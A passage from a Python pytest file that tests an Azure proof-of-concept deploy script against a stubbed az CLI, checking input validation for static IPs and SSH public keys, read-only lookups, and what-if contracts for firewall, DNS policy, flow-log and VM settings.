                               ["resource", "list", "vm"]], calls
    (show,) = [c for c in calls if _is(c, "resource", "show")]
    assert "cae-fap-agent-poc" in show and "properties.staticIp" in show, show
    _assert_no_side_effect_calls(calls)


# Lookup answers the script must refuse, before any deployment call: env overrides, stderr fragment.
# Existence is never inferred from error text, so an error that merely mentions a not-found
# token stops the script like any other.
_BAD_LOOKUPS = {
    "show-parent-resource-not-found": ({"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200",
                                        "AZ_STUB_SHOW_ERROR": "(ParentResourceNotFound) Failed to perform 'read'"},
                                       "could not read gateway environment cae-fap-agent-poc"),
    "show-error-mentions-the-token": ({"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200",
                                       "AZ_STUB_SHOW_ERROR": "(AuthorizationFailed) no access; see aka.ms/ResourceNotFound-help"},
                                      "could not read gateway environment cae-fap-agent-poc"),
    "list-error-mentions-the-token": ({"AZ_STUB_GROUP_EXISTS": "true",
                                       "AZ_STUB_LIST_ERROR": "(AuthorizationFailed) see aka.ms/ResourceNotFound-help"},
                                      "could not list environments in rg-fap-agent-poc"),
    "group-exists-error-mentions-the-token": ({"AZ_STUB_GROUP_ERROR": "(ResourceGroupNotFound) or rather, throttled"},
                                              "could not check whether resource group rg-fap-agent-poc exists"),
    "group-exists-garbage": ({"AZ_STUB_GROUP_EXISTS": "maybe"}, "unexpected answer from az group exists"),
    "group-exists-capitalised": ({"AZ_STUB_GROUP_EXISTS": "True"}, "unexpected answer from az group exists"),
    "group-exists-empty": ({"AZ_STUB_GROUP_EXISTS": ""}, "unexpected answer from az group exists"),
    "list-returns-2": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "2"},
                       "unexpected count of environments named cae-fap-agent-poc"),
    "list-returns-garbage": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "[]"},
                             "unexpected count of environments named cae-fap-agent-poc"),
    "list-returns-empty": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": ""},
                           "unexpected count of environments named cae-fap-agent-poc"),
    "list-returns-01": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "01"},
                        "unexpected count of environments named cae-fap-agent-poc"),
    # The environment exists but reports no usable static IP (N3).
    "show-returns-empty": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "1", "AZ_STUB_SHOW_OUTPUT": ""},
                           "exists but reports no usable static IP: ''"),
    "show-returns-none": ({"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "1", "AZ_STUB_SHOW_OUTPUT": "None"},
                          "exists but reports no usable static IP: 'None'"),
}


@pytest.mark.parametrize("case", sorted(_BAD_LOOKUPS))
def test_deploy_script_stops_on_an_unclear_environment_lookup(case, tmp_path):
    env, message = _BAD_LOOKUPS[case]
    for args, extra in (((), {}), (("--apply",), {}), (("--apply",), {"FAP_POC_GATEWAY_STATIC_IP": "10.40.0.200"})):
        proc, calls = _run_deploy(tmp_path, *args, env_extra={**env, **extra})
        assert proc.returncode == 1, (args, extra, proc.stdout)
        assert message in proc.stderr, (args, extra, proc.stderr)
        assert not any(c[0] == "deployment" for c in calls), calls
        _assert_no_side_effect_calls(calls)


def test_deploy_script_second_pass_passes_the_static_ip_to_what_if_and_create(tmp_path):
    """WI#24 second pass: the value matches the deployed static IP, and the same gatewayStaticIp
    goes to the what-if and to the create."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"FAP_POC_GATEWAY_STATIC_IP": "10.40.0.200",
                                                              "AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200"})
    assert proc.returncode == 0, proc.stderr
    deploys = [c for c in calls if c[0] == "deployment"]
    assert [c[:3] for c in deploys] == [["deployment", "sub", "what-if"], ["deployment", "sub", "create"],
                                        ["deployment", "sub", "list"]], calls
    for call in deploys[:2]:
        assert _params(call) == [f"pushHostSshPublicKey={PLACEHOLDER_SSH_PUBLIC_KEY}", "gatewayStaticIp=10.40.0.200"], call
    _assert_no_side_effect_calls(calls)


# Values the script refuses before any az call: (value, stderr fragment).
_BAD_STATIC_IPS = {
    "cidr-not-an-address": ("10.40.0.0/24", "not an IPv4 address"),
    "octet-999": ("10.40.0.999", "not an IPv4 address"),
    "octet-256": ("10.40.0.256", "not an IPv4 address"),
    "leading-zeros": ("010.040.000.200", "not an IPv4 address"),
    "three-octets": ("10.40.200", "not an IPv4 address"),
    "trailing-space": ("10.40.0.200 ", "not an IPv4 address"),
    "public-ip": ("203.0.113.10", "is outside the gateway subnet 10.40.0.0/24"),
    "sandbox-subnet-ip": ("10.40.2.5", "is outside the gateway subnet 10.40.0.0/24"),
    "private-endpoint-subnet-ip": ("10.40.1.4", "is outside the gateway subnet 10.40.0.0/24"),
}


@pytest.mark.parametrize("case", sorted(_BAD_STATIC_IPS))
def test_deploy_script_rejects_a_bad_static_ip_before_any_az_call(case, tmp_path):
    value, message = _BAD_STATIC_IPS[case]
    for args in ((), ("--apply",)):
        proc, calls = _run_deploy(tmp_path, *args, env_extra={"FAP_POC_GATEWAY_STATIC_IP": value,
                                                              "AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200"})
        assert proc.returncode == 1, proc.stdout
        assert message in proc.stderr, proc.stderr
        assert calls == [], calls


def test_deploy_script_refuses_a_static_ip_that_differs_from_the_deployed_one(tmp_path):
    for args in ((), ("--apply",)):
        proc, calls = _run_deploy(tmp_path, *args, env_extra={"FAP_POC_GATEWAY_STATIC_IP": "10.40.0.201",
                                                              "AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200"})
        assert proc.returncode == 1, proc.stdout
        assert "does not match cae-fap-agent-poc's deployed static IP 10.40.0.200" in proc.stderr, proc.stderr
        assert not any(c[0] == "deployment" for c in calls), calls


def test_deploy_script_apply_refuses_to_widen_back_when_the_variable_is_unset(tmp_path):
    """Gateway environment deployed, variable unset: --apply refuses (no deployment call at all)."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200"})
    assert proc.returncode == 1, proc.stdout
    assert "set FAP_POC_GATEWAY_STATIC_IP=10.40.0.200" in proc.stderr, proc.stderr
    assert not any(c[0] == "deployment" for c in calls), calls


def test_deploy_script_dry_run_warns_when_the_variable_is_unset(tmp_path):
    """Gateway environment deployed, variable unset: a dry run warns and previews without parameters."""
    proc, calls = _run_deploy(tmp_path, env_extra={"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200"})
    assert proc.returncode == 0, proc.stderr
    assert "WARNING" in proc.stderr and "--apply would refuse" in proc.stderr, proc.stderr
    assert [c[:3] for c in calls if c[0] == "deployment"] == [["deployment", "sub", "what-if"]], calls
    assert not any(a.startswith("gatewayStaticIp=") for c in calls for a in c), calls


def test_deploy_script_refuses_a_static_ip_before_the_environment_exists(tmp_path):
    """First pass with the variable set: the address cannot be known yet, so the script stops."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"FAP_POC_GATEWAY_STATIC_IP": "10.40.0.200"})
    assert proc.returncode == 1, proc.stdout
    assert "does not exist yet" in proc.stderr, proc.stderr
    assert not any(c[0] == "deployment" for c in calls), calls


def test_deploy_script_stops_when_the_environment_lookup_fails(tmp_path):
    """A failed read of an existing environment stops the script rather than assuming a first pass."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra={"AZ_STUB_GATEWAY_STATIC_IP": "10.40.0.200",
                                                              "AZ_STUB_SHOW_ERROR": "(AuthorizationFailed) nope"})
    assert proc.returncode == 1, proc.stdout
    assert "could not read gateway environment cae-fap-agent-poc" in proc.stderr, proc.stderr
    assert not any(c[0] == "deployment" for c in calls), calls


def test_deploy_script_rejects_unknown_arguments_without_calling_az(tmp_path):
    proc, calls = _run_deploy(tmp_path, "--yes")
    assert proc.returncode == 2
    assert calls == []


def _assert_no_side_effect_calls(calls: list[list[str]]) -> None:
    for c in calls:
        assert not _is(c, "account", "set"), "deploy.sh must not change the CLI default subscription"
        # The only group/resource calls are the read-only gateway-environment lookup.
        if c[0] == "group":
            assert _is(c, "group", "exists"), f"deploy.sh must not create/delete groups directly: {c}"
        if c[0] == "resource":
            assert _is(c, "resource", "list") or _is(c, "resource", "show"), f"deploy.sh may only read resources: {c}"
        # The deployment calls are the what-if, the create and the read-only read-back.
        if c[0] == "deployment":
            assert c[1:3] in (["sub", "what-if"], ["sub", "create"], ["sub", "list"]), (
                f"unexpected deployment call: {c}")
        # WI#27: the one feature call is the read-only EncryptionAtHost lookup (never a register).
        if c[0] == "feature":
            assert _is(c, "feature", "show") and "EncryptionAtHost" in c, f"deploy.sh may only read the feature: {c}"
        # Besides these, only the template build (`az <cli> build`) runs.
        assert c[0] in ("account", "deployment", "group", "resource", "feature") or c[1:2] == ["build"], (
            f"unexpected az call: {c}")
        if c[0] in ("account", "deployment", "group", "resource", "feature"):
            i = c.index("--subscription")
            assert c[i + 1] == "development-platfrom-st", c


# WI#27: push host key values the script refuses before any az call: value -> stderr fragment.
_BAD_PUSH_KEYS = {
    "unset": ("", "FAP_POC_PUSH_HOST_SSH_PUBLIC_KEY is not set"),
    "private-key": ("-----BEGIN OPENSSH PRIVATE KEY-----", "is not a one-line OpenSSH public key"),
    "private-in-comment": (PLACEHOLDER_SSH_PUBLIC_KEY + " PRIVATE", "is not a one-line OpenSSH public key"),
    "two-lines": (PLACEHOLDER_SSH_PUBLIC_KEY + "\n" + PLACEHOLDER_SSH_PUBLIC_KEY, "is not a one-line OpenSSH public key"),
    "other-type": ("ssh-dss AAAAB3NzaC1kc3M=", "is not a one-line OpenSSH public key"),
    "not-base64": ("ssh-ed25519 not*base64", "is not a one-line OpenSSH public key"),
    "a-password": ("hunter2", "is not a one-line OpenSSH public key"),
}


@pytest.mark.parametrize("case", sorted(_BAD_PUSH_KEYS))
def test_deploy_script_refuses_a_bad_push_host_key_before_any_az_call(case, tmp_path):
    value, message = _BAD_PUSH_KEYS[case]
    for args in ((), ("--apply",)):
        proc, calls = _run_deploy(tmp_path, *args, env_extra={"FAP_POC_PUSH_HOST_SSH_PUBLIC_KEY": value})
        assert proc.returncode == 1, proc.stdout
        assert message in proc.stderr, proc.stderr
        assert calls == [], calls


def test_deploy_script_accepts_a_commented_push_host_key(tmp_path):
    key = PLACEHOLDER_SSH_PUBLIC_KEY + " fap-push-placeholder"
    proc, calls = _run_deploy(tmp_path, env_extra={"FAP_POC_PUSH_HOST_SSH_PUBLIC_KEY": key})
    assert proc.returncode == 0, proc.stderr
    (what_if,) = [c for c in calls if _is(c, "deployment", "sub", "what-if")]
    assert _params(what_if) == [f"pushHostSshPublicKey={key}"], what_if
    assert key not in proc.stdout + proc.stderr, "the key is passed to az, not printed"


@pytest.mark.parametrize("env_extra", [{"AZ_STUB_FEATURE_STATE": "NotRegistered"}, {"AZ_STUB_FEATURE_STATE": "Registering"},
                                       {"AZ_STUB_FEATURE_STATE": ""}, {"AZ_STUB_FEATURE_ERROR": "(AuthorizationFailed) stub"}],
                         ids=["not-registered", "registering", "empty", "lookup-error"])
def test_deploy_script_apply_refuses_without_encryption_at_host(env_extra, tmp_path):
    """WI#27: the push host sets encryption at host. Unless the subscription feature reads back as
    exactly Registered, --apply stops before any deployment call (a failed deployment could leave
    the firewall running) and names the operator's one-time fix; a dry run warns and previews."""
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra=env_extra)
    assert proc.returncode == 1, proc.stdout
    assert "Microsoft.Compute/EncryptionAtHost" in proc.stderr and "az feature register" in proc.stderr, proc.stderr
    assert not any(c[0] == "deployment" for c in calls), calls
    _assert_no_side_effect_calls(calls)
    proc, calls = _run_deploy(tmp_path, env_extra=env_extra)
    assert proc.returncode == 0, proc.stderr
    assert "WARNING" in proc.stderr and "--apply would refuse" in proc.stderr, proc.stderr
    assert [c[:3] for c in calls if c[0] == "deployment"] == [["deployment", "sub", "what-if"]], calls
    _assert_no_side_effect_calls(calls)


# WI#27 fix round 1 (R9): a second syntactically valid ed25519 public key that is not the placeholder
# (its 32 key bytes are 0x11 each; nobody holds a private key for it). Never key material.
OTHER_SSH_PUBLIC_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBERERERERERERERERERERERERERERERERERERERERERE"
# The resource group exists, the gateway environment does not: a first pass that still looks the VM up.
_RG_WITHOUT_ENV = {"AZ_STUB_GROUP_EXISTS": "true", "AZ_STUB_ENV_COUNT": "0"}


def test_deploy_script_apply_refuses_a_push_host_key_that_differs_from_the_deployed_one(tmp_path):
    """WI#27 fix round 1 (R9): Azure does not change a VM's SSH keys in place, so with the push host
    deployed under another key --apply stops before any deployment call (a dry run warns and
    previews). Neither key is ever printed."""
    env = {**_RG_WITHOUT_ENV, "AZ_STUB_VM_KEY": OTHER_SSH_PUBLIC_KEY}
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra=env)
    assert proc.returncode == 1, proc.stdout
    assert "differs from the key deployed on vm-fap-push" in proc.stderr, proc.stderr
    assert not any(c[0] == "deployment" for c in calls), calls
    (show,) = [c for c in calls if _is(c, "resource", "show")]
    assert "vm-fap-push" in show and "properties.osProfile.linuxConfiguration.ssh.publicKeys[0].keyData" in show, show
    for key in (OTHER_SSH_PUBLIC_KEY, PLACEHOLDER_SSH_PUBLIC_KEY):
        assert key.split()[1] not in proc.stdout + proc.stderr, "an SSH key was printed"
    _assert_no_side_effect_calls(calls)
    proc, calls = _run_deploy(tmp_path, env_extra=env)
    assert proc.returncode == 0, proc.stderr
    assert "WARNING" in proc.stderr and "--apply would refuse" in proc.stderr, proc.stderr
    assert [c[:3] for c in calls if c[0] == "deployment"] == [["deployment", "sub", "what-if"]], calls
    for key in (OTHER_SSH_PUBLIC_KEY, PLACEHOLDER_SSH_PUBLIC_KEY):
        assert key.split()[1] not in proc.stdout + proc.stderr, "an SSH key was printed"
    _assert_no_side_effect_calls(calls)


def test_deploy_script_accepts_the_deployed_push_host_key_whatever_its_comment(tmp_path):
    """The keys are compared by type and body: the same key with another comment is the same key."""
    env = {**_RG_WITHOUT_ENV, "AZ_STUB_VM_KEY": PLACEHOLDER_SSH_PUBLIC_KEY + " someone@somewhere"}
    proc, calls = _run_deploy(tmp_path, "--apply", env_extra=env)
    assert proc.returncode == 0, proc.stderr
    assert "differs" not in proc.stderr, proc.stderr
    assert _lookups(calls) == [["group", "exists"], ["resource", "list"], ["resource", "list", "vm"],
                               ["resource", "show", "vm"]], calls
    _assert_no_side_effect_calls(calls)


@pytest.mark.parametrize("env_extra, message", [
    ({"AZ_STUB_VM_COUNT": "1"}, "exists but reports no usable SSH public key"),
    ({"AZ_STUB_VM_KEY": "None"}, "exists but reports no usable SSH public key"),
    ({"AZ_STUB_VM_COUNT": "2"}, "unexpected count of virtual machines named vm-fap-push"),
    ({"AZ_STUB_VM_KEY": PLACEHOLDER_SSH_PUBLIC_KEY, "AZ_STUB_VM_SHOW_ERROR": "(AuthorizationFailed) stub"},
     "could not read push host vm-fap-push's SSH public key"),
], ids=["empty-key", "none-key", "two-vms", "show-error"])
def test_deploy_script_stops_on_an_unclear_push_host_lookup(env_extra, message, tmp_path):
    for args in ((), ("--apply",)):
        proc, calls = _run_deploy(tmp_path, *args, env_extra={**_RG_WITHOUT_ENV, **env_extra})
        assert proc.returncode == 1, (args, proc.stdout)
        assert message in proc.stderr, (args, proc.stderr)
        assert not any(c[0] == "deployment" for c in calls), calls
        _assert_no_side_effect_calls(calls)


def test_gate_protects_infra():
    gate = json.loads((ROOT / ".claude" / "gate.json").read_text())
    assert "infra/**" in gate["protected"]


# --------------------------------------------------------------------------- what-if contract
# _check_what_if is pure logic over an `az deployment sub what-if` result. Its positive and
# negative cases run here against a synthetic payload (shaped like a real first-deploy
# what-if; no login needed). The azure-marked test below applies it to the live answer.


def _change_type(change: dict) -> str:
    payload = change.get("after") or change.get("before") or {}
    return payload.get("type", "")


def _unsupported_gateway_dns(change: dict, rg_id: str) -> str | None:
    """The gatewayDns.bicep symbol an Unsupported change names, if (and only if) it is what-if's
    WhatIfUnidentifiableResource answer for that resource: before the first deploy the gateway
    environment's default domain does not exist, so what-if cannot name the zone, its record or
    its link. The live resource id is an unevaluated `[resourceId('<sub>', '<rg>', '<type>',
    <names>)]`: its first three arguments must be this subscription, this resource group and
    exactly the named symbol's type (the zone, its A record, its VNet link), and its names must
    come from the GATEWAY environment's default domain. A payload type, when present, must be
    that symbol's type too. Anything else Unsupported is a failure."""
    reason = change.get("unsupportedReason") or ""
    rid = (change.get("resourceId") or "").lower()
    m = re.search(r"'properties\.template\.resources\.gatewayDns\.properties\.template\.resources\.(\w+)'", reason)
    if not (m and m.group(1) in GATEWAY_DNS_TYPES and "aka.ms/whatifunidentifiableresource" in reason.lower()
            and f"/microsoft.app/managedenvironments/{GATEWAY_ENV}'" in rid and ").defaultdomain" in rid):
        return None
    symbol = m.group(1)
    sub, rg = re.fullmatch(r"/subscriptions/([^/]+)/resourcegroups/([^/]+)", rg_id.lower()).groups()
    head = re.match(r"\[resourceid\('([^']*)', '([^']*)', '([^']*)', ", rid)
    if not head or head.groups() != (sub, rg, GATEWAY_DNS_TYPES[symbol].lower()):
        return None
    payload_type = (change.get("after") or {}).get("type")
    if payload_type and payload_type != GATEWAY_DNS_TYPES[symbol]:
        return None
    return symbol


def _network_watcher_name() -> str:
    """NetworkWatcher_<region>, as constants.bicep derives it."""
    return _const("networkWatcherName").replace("${location}", _const("location"))


def _subst_value(value, subst: dict[str, str]):
    """A pinned spec value with its leading placeholder (if any) replaced by its resolved value."""
    if not isinstance(value, str):
        return value
    for placeholder, resolved in subst.items():
        if value.startswith(placeholder):
            return resolved + value[len(placeholder):]
    return value


def _check_what_if_routes(by_type: dict, subnets: dict, subst: dict[str, str]) -> None:
    """Mirrors _check_routes on resolved values, plus: no route wider than /32 covers a registry
    endpoint except the default route (which the endpoints' /32 VnetLocal routes beat)."""
    tables = {a["name"]: a for a in by_type.get("Microsoft.Network/routeTables", [])}
    assert set(tables) == set(EXPECTED_ROUTES), f"route tables drifted: {sorted(tables)}"
    for subnet, rt_name in SUBNET_ROUTE_TABLES.items():
        bound = ((subnets[subnet].get("routeTable") or {}).get("id") or "").lower()
        assert bound == tables[rt_name]["id"].lower(), (
            f"subnet {subnet} is not bound to its route table {rt_name}: {subnets[subnet].get('routeTable')}")
    endpoints = [ipaddress.ip_address(ip) for ip in EXPECTED_ENDPOINT_IPS.values()]
    for name, rt in tables.items():
        rp = rt.get("properties") or {}
        assert rp.get("disableBgpRoutePropagation") is True, f"route table {name} propagates gateway routes"
        got = _route_spec(rp.get("routes") or [], name)
        for rname, (prefix, _, _) in got.items():
            net = ipaddress.ip_network(str(prefix), strict=False)
            covered = [str(ip) for ip in endpoints if ip in net]
            assert net.prefixlen in (0, 32) or not covered, (
                f"route wider than /32 covers registry endpoints: {name} {rname} {prefix} -> {covered}")
        want = {r: tuple(_subst_value(v, subst) for v in spec) for r, spec in EXPECTED_ROUTES[name].items()}
        assert got == want, f"route table {name} routes drifted: {got}"


def _check_what_if_firewall(by_type: dict, subnet_ids: dict[str, str], prefixes: dict[str, str]) -> None:
    """Mirrors _check_firewall on resolved values: Basic, its policy, the data plane on
    AzureFirewallSubnet and management on AzureFirewallManagementSubnet, exactly the two public
    IPs and both attached to it, the private IP (once read back) the routes' next hop, and exactly
    the pinned application rules."""
    (fw,) = by_type["Microsoft.Network/azureFirewalls"]
    (policy,) = by_type["Microsoft.Network/firewallPolicies"]
    fp = fw.get("properties") or {}
    sku = fp.get("sku") or {}
    assert (sku.get("name"), sku.get("tier")) == ("AZFW_VNet", "Basic"), f"firewall SKU drifted: {sku}"
    assert ((fp.get("firewallPolicy") or {}).get("id") or "").lower() == policy["id"].lower(), (
        f"firewall policy drifted: {fp.get('firewallPolicy')}")
    pips = {a["id"].lower(): a for a in by_type["Microsoft.Network/publicIPAddresses"]}
    ipcs = fp.get("ipConfigurations") or []
    assert len(ipcs) == 1, f"firewall IP configurations drifted: {ipcs}"
    attached = set()
    for role, ipc, subnet in (("data", ipcs[0], FW_SUBNET_NAME),
                              ("management", fp.get("managementIpConfiguration") or {}, FW_MGMT_SUBNET_NAME)):
        ip = ipc.get("properties") or {}
        got = ((ip.get("subnet") or {}).get("id") or "").lower()
        assert got == subnet_ids[subnet], f"firewall {role} IP configuration is not on {subnet}: {got}"
        attached.add(((ip.get("publicIPAddress") or {}).get("id") or "").lower())
    assert attached == set(pips), f"public IP not attached to the firewall: {sorted(set(pips) - attached)}"
    for pip in pips.values():
        assert ((pip.get("sku") or {}).get("name"), (pip.get("properties") or {}).get("publicIPAllocationMethod")) == (
            "Standard", "Static"), f"public IP drifted: {pip['name']}"
    private = (ipcs[0].get("properties") or {}).get("privateIPAddress")
    assert not private or private == EXPECTED_FIREWALL_PRIVATE_IP, (
        f"firewall private IP {private} is not the routes' next hop {EXPECTED_FIREWALL_PRIVATE_IP}")
    pp = policy.get("properties") or {}
    assert (pp.get("sku") or {}).get("tier") == "Basic" and pp.get("threatIntelMode") == "Alert", (
        f"firewall policy drifted: {pp.get('sku')} {pp.get('threatIntelMode')}")
    for key in ("basePolicy", "dnsSettings", "explicitProxy", "intrusionDetection", "transportSecurity", "snat"):
        assert not pp.get(key), f"firewall policy drifted: sets {key}={pp.get(key)!r}"
    groups = {}
    for rcg in by_type["Microsoft.Network/firewallPolicies/ruleCollectionGroups"]:
        assert rcg["id"].lower().startswith(policy["id"].lower() + "/rulecollectiongroups/"), (
            f"rule collection group is not on the policy: {rcg['id']}")
        groups[rcg["name"]] = rcg.get("properties") or {}
    back = {prefixes[ACA_SUBNET_NAME]: "<infra>", prefixes[SANDBOX_SUBNET_NAME]: "<sandbox>",
            prefixes[BUILD_SUBNET_NAME]: "<build>"}
    rules = _firewall_rules(groups, lambda values: [back.get(v, v) for v in values])
    _check_firewall_fqdns(rules)
    assert set(rules) == set(EXPECTED_FIREWALL_RULES), f"firewall rule collection groups drifted: {sorted(rules)}"
    for gname, want in EXPECTED_FIREWALL_RULES.items():
        assert rules[gname] == want, f"firewall rules drifted: {gname}: {rules[gname]}"


# Before the first deploy the gateway domain list's entry is what-if's unevaluated reference to
# the GATEWAY environment's default domain (that environment does not exist yet).
_UNRESOLVED_GATEWAY_DOMAIN = re.compile(
    r"\[format\('\{0\}\.', reference\('/subscriptions/[^/']+/resourceGroups/[^/']+/providers/"
    rf"Microsoft\.App/managedEnvironments/{GATEWAY_ENV}', '[^']+'\)\.defaultDomain\)\]")


def _check_what_if_dns(by_type: dict, vnet: dict, registries: dict, gateway_env: dict, first_deploy: bool) -> None:
    """Mirrors _check_dns_policy on resolved values: the rules (all enabled, none Alert, `.` Block at
    65000), the exact allowlist under the parent rule with the registries' real names, `.` alone in
    the block list, the gateway entry (the gateway environment's default domain once it exists),
    and one VNet link to the PoC VNet."""
    (policy,) = by_type["Microsoft.Network/dnsResolverPolicies"]
    lists = {a["name"]: list((a.get("properties") or {}).get("domains") or [])
             for a in by_type["Microsoft.Network/dnsResolverDomainLists"]}
    rules: dict[str, tuple] = {}
    for rule in by_type["Microsoft.Network/dnsResolverPolicies/dnsSecurityRules"]:
        assert rule["id"].lower().startswith(policy["id"].lower() + "/dnssecurityrules/"), (
            f"DNS rule is not on the PoC policy: {rule['id']}")
        rp = rule.get("properties") or {}
        refs = [((x or {}).get("id") or "").rsplit("/", 1)[-1] for x in rp.get("dnsResolverDomainLists") or []]
        assert len(refs) == 1 and refs[0] in lists, f"DNS rule {rule['name']} domain lists drifted: {refs}"
        rules[rule["name"]] = (rp.get("priority"), (rp.get("action") or {}).get("actionType"), refs[0],
                               rp.get("dnsSecurityRuleState"), lists[refs[0]])
    _check_dns_rule_actions(rules)
    assert {k: v[:3] for k, v in rules.items()} == EXPECTED_DNS_RULES, f"DNS rules drifted: { {k: v[:3] for k, v in rules.items()} }"
    assert set(lists) == {v[2] for v in EXPECTED_DNS_RULES.values()}, f"DNS domain lists drifted: {sorted(lists)}"
    allow = lists["dnsdl-fap-allow"]
    _check_dns_parent_rule(allow)
    names = {"<gateway-registry>": registries["gateway"]["name"], "<sandbox-registry>": registries["sandbox"]["name"],
             "<location>": _const("location")}
    want = [functools.reduce(lambda d, kv: d.replace(*kv), names.items(), d) for d in EXPECTED_DNS_ALLOWLIST]
    assert sorted(allow) == sorted(want), f"DNS allowlist drifted: {sorted(set(allow) ^ set(want))}"
    assert lists["dnsdl-fap-block-all"] == list(DNS_BLOCK_ALL), f"DNS block-all list drifted: {lists['dnsdl-fap-block-all']}"
    gateway = lists["dnsdl-fap-gateway"]
    if first_deploy:
        assert len(gateway) == 1 and _UNRESOLVED_GATEWAY_DOMAIN.fullmatch(gateway[0]), f"DNS gateway list drifted: {gateway}"
    else:
        domain = (gateway_env.get("properties") or {}).get("defaultDomain")
        assert domain, "gateway environment reports no defaultDomain once deployed"
        _check_dns_parent_rule(gateway)
        assert gateway == [f"{domain}."], f"DNS gateway list drifted: {gateway}"
    links = by_type["Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks"]
    assert len(links) == 1 and links[0]["id"].lower().startswith(policy["id"].lower() + "/virtualnetworklinks/"), (
        f"DNS policy link drifted: {[lk['id'] for lk in links]}")
    linked = (((links[0].get("properties") or {}).get("virtualNetwork")) or {}).get("id") or ""
    assert linked.lower() == vnet["id"].lower(), f"DNS policy is not linked to the PoC VNet: {linked}"


def _check_what_if_flow_log(by_type: dict, flow_log_id: str, subnet_ids: dict[str, str]) -> None:
    """Mirrors _check_flow_logs on resolved values: the flow log is the pinned child of the
    subscription's Network Watcher, on snet-aca-sandbox, enabled, JSON v2, 30-day retention, no
    traffic analytics, writing to the PoC storage account, whose pinned properties hold."""
    (fl,) = by_type["Microsoft.Network/networkWatchers/flowLogs"]
    (st,) = by_type["Microsoft.Storage/storageAccounts"]
    assert fl["id"].lower() == flow_log_id, f"flow log drifted: {fl['id']}"
    fp = fl.get("properties") or {}
    target = (fp.get("targetResourceId") or "").lower()
    assert target == subnet_ids[SANDBOX_SUBNET_NAME], f"flow log is not on {SANDBOX_SUBNET_NAME}: {target}"
    assert (fp.get("storageId") or "").lower() == st["id"].lower(), "flow log storage is not the PoC storage account"
    got = (fp.get("enabled"), fp.get("format"), fp.get("retentionPolicy"))
    assert got == (True, {"type": "JSON", "version": 2}, {"days": FLOW_LOG_RETENTION_DAYS, "enabled": True}), (
        f"flow log drifted: {got}")
    analytics = ((fp.get("flowAnalyticsConfiguration") or {}).get("networkWatcherFlowAnalyticsConfiguration") or {})
    assert not analytics.get("enabled"), f"flow log sends traffic analytics: {analytics}"
    kind, sku, props = EXPECTED_STORAGE
    sp = st.get("properties") or {}
    assert (st.get("kind"), (st.get("sku") or {}).get("name")) == (kind, sku["name"]), (
        f"flow-log storage drifted: {st.get('kind')} {st.get('sku')}")
    for key, value in props.items():
        if key == "networkAcls":
            acl = sp.get("networkAcls") or {}
            assert (acl.get("defaultAction"), acl.get("bypass")) == ("Deny", "AzureServices") and not acl.get(
                "ipRules") and not acl.get("virtualNetworkRules"), f"flow-log storage drifted: networkAcls={acl}"
        else:
            assert sp.get(key) == value, f"flow-log storage drifted: {key}={sp.get(key)!r}"


def _check_what_if_probe_job(by_type: dict, envs: dict) -> None:
    """Mirrors _check_probe_job on resolved values: the one job, in the sandbox environment, the
    pinned image only, manual trigger, no secrets, registry credentials or volumes."""
    (job,) = by_type["Microsoft.App/jobs"]
    jp = job.get("properties") or {}
    env = (jp.get("environmentId") or "").lower()
    assert env == envs[SANDBOX_ENV]["id"].lower(), f"probe job is not in the sandbox environment: {env}"
    containers = (jp.get("template") or {}).get("containers") or []
    assert [c.get("image") for c in containers] == [PROBE_IMAGE], f"probe job image drifted: {[c.get('image') for c in containers]}"
    cfg = jp.get("configuration") or {}
    assert cfg.get("triggerType") == "Manual", f"probe job trigger drifted: {cfg.get('triggerType')}"
    for key, value in (("secrets", cfg.get("secrets")), ("registries", cfg.get("registries")),
                       ("volumes", (jp.get("template") or {}).get("volumes"))):
        assert not value, f"probe job drifted: sets {key}={value!r}"


def _check_what_if_workspaces(by_type: dict) -> dict[str, dict]:
    """All three workspaces (SKU, local auth when shown) and their cap alerts (each enabled, on its own
    workspace, the documented query). Returns {workspace name: workspace}."""
    laws = {a["name"]: a for a in by_type["Microsoft.OperationalInsights/workspaces"]}
    assert set(laws) == set(WORKSPACES), f"workspaces drifted: {sorted(laws)}"
    for law in laws.values():
        lp = law.get("properties") or {}
        assert (lp.get("sku") or {}).get("name") == "PerGB2018", f"workspace SKU drifted: {lp.get('sku')}"
        if "disableLocalAuth" in (lp.get("features") or {}):
            assert lp["features"]["disableLocalAuth"] is True, f"workspace local auth is not disabled: {lp['features']}"
    alerts = {a["name"]: a for a in by_type["Microsoft.Insights/scheduledQueryRules"]}
    assert set(alerts) == {f"alert-{n}-daily-cap" for n in WORKSPACES}, f"cap alerts drifted: {sorted(alerts)}"
    for name, law in laws.items():
        ap = alerts[f"alert-{name}-daily-cap"].get("properties") or {}
        queries = [c.get("query") for c in ((ap.get("criteria") or {}).get("allOf") or [])]
        got = (ap.get("enabled"), [s.lower() for s in ap.get("scopes") or []], queries)
        assert got == (True, [law["id"].lower()], [CAP_ALERT_QUERY]), f"cap alert drifted: {name}: {got}"
    return laws


# How what-if shows a value it masks (the push host's SSH key path and data, its customData).
WHAT_IF_MASK = "*******"


def _check_what_if_push_host(by_type: dict, subnet_ids: dict[str, str], push_id: str) -> None:
    """Mirrors _check_push_host on resolved values: the VM's one NIC in snet-build with no public
    IP, the pinned size, image version, security profile and key-only login, and exactly the push
    identity attached. (What-if masks the SSH key's path and data.)"""
    (vm,) = by_type["Microsoft.Compute/virtualMachines"]
